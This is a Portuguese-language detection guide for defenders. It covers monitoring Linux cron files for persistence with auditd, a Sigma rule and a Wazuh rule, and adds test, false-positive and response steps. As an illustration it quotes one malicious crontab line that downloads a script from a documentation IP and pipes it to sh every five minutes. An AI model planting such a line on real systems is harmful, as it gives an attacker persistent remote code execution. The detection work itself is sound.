---
title: "Arquivos de agendamento (cron) alterados"
plataforma: Linux
fonte: "auditd (watch nos diretórios do cron)"
tatica: Persistência
mitre: [T1053.003]
severidade: Média
teste: Produção
resumo: "Alteração em /etc/crontab, /etc/cron.* ou crontabs de usuários, mecanismo de persistência número um no Linux."
---

## O que detecta

Qualquer **escrita ou mudança de atributo** em arquivos de agendamento do cron:

- `/etc/crontab`
- `/etc/cron.d/`, `/etc/cron.hourly/`, `/etc/cron.daily/`, `/etc/cron.weekly/`, `/etc/cron.monthly/`
- `/var/spool/cron/` (crontabs de usuários, criados com `crontab -e`)

## Por que importa

Mineradores de criptomoeda, botnets e operadores humanos usam o cron para **voltar a executar** depois de um
reinício ou de terem o processo encerrado. Uma linha como esta é típica:

```text
*/5 * * * * curl -fsSL http://203.0.113.50/x.sh | sh
```

## Log necessário

O **auditd** com regras de *watch*. Crie o arquivo `/etc/audit/rules.d/cron.rules`:

```text
-w /etc/crontab -p wa -k cron_persist
-w /etc/cron.d/ -p wa -k cron_persist
-w /etc/cron.hourly/ -p wa -k cron_persist
-w /etc/cron.daily/ -p wa -k cron_persist
-w /etc/cron.weekly/ -p wa -k cron_persist
-w /etc/cron.monthly/ -p wa -k cron_persist
-w /var/spool/cron/ -p wa -k cron_persist
```

Carregue e confira:

```bash
sudo augenrules --load
sudo auditctl -l | grep cron_persist
```

No agente Wazuh, colete o `/var/log/audit/audit.log` com `<log_format>audit</log_format>`.

## Regra Sigma

```yaml
title: Arquivos do cron alterados
id: 090747c1-e50e-4385-95b5-2d49db268af5
status: experimental
description: Detecta escrita em arquivos e diretórios do cron via auditd
author: 4n4l1st4
date: 2026-12-10
tags:
  - attack.persistence
  - attack.execution
  - attack.t1053.003
logsource:
  product: linux
  service: auditd
detection:
  selection:
    type: 'PATH'
    name|startswith:
      - '/etc/cron'
      - '/var/spool/cron/'
  condition: selection
falsepositives:
  - Instalação de pacotes que trazem tarefas do cron
  - Ferramentas de automação (Ansible, Puppet)
level: medium
```

## Regra Wazuh

```xml
<group name="local,audit,persistence,">
  <rule id="100320" level="10">
    <if_group>audit</if_group>
    <field name="audit.key">^cron_persist$</field>
    <description>Cron alterado: $(audit.file.name) pelo comando $(audit.exe) (usuário auid=$(audit.auid))</description>
    <mitre>
      <id>T1053.003</id>
    </mitre>
  </rule>
</group>
```

O campo `audit.auid` mostra o **usuário que fez login originalmente**, mesmo que ele tenha usado `sudo` antes.

## Como testar

**Seguro em produção.** O arquivo criado não tem nenhuma tarefa e é removido em seguida.

```bash
sudo touch /etc/cron.d/teste-deteccao
sudo rm /etc/cron.d/teste-deteccao
```

**Resultado esperado:** alertas de nível 10 com `/etc/cron.d/teste-deteccao` e o comando `touch` (depois `rm`).

Para conferir direto no auditd:

```bash
sudo ausearch -k cron_persist -i | tail -20
```

## Falsos positivos

Instalação de pacotes (`apt`, `dnf` criam arquivos em `/etc/cron.d/`), ferramentas de configuração (Ansible,
Puppet) e administradores. Filtre pelo **executável** (`audit.exe` = `/usr/bin/dpkg`, `/usr/bin/rpm`) e pelo
horário das janelas de mudança.

## Resposta

1. Leia o arquivo alterado: qual comando a tarefa executa?
2. Sinais fortes de malícia: `curl` ou `wget` com pipe para `sh`, binários em `/tmp` ou `/dev/shm`, conteúdo em
   Base64, conexões para IPs sem nome.
3. Remova a tarefa, encerre o processo, colete o script baixado e procure o mesmo IP/URL em outros servidores.
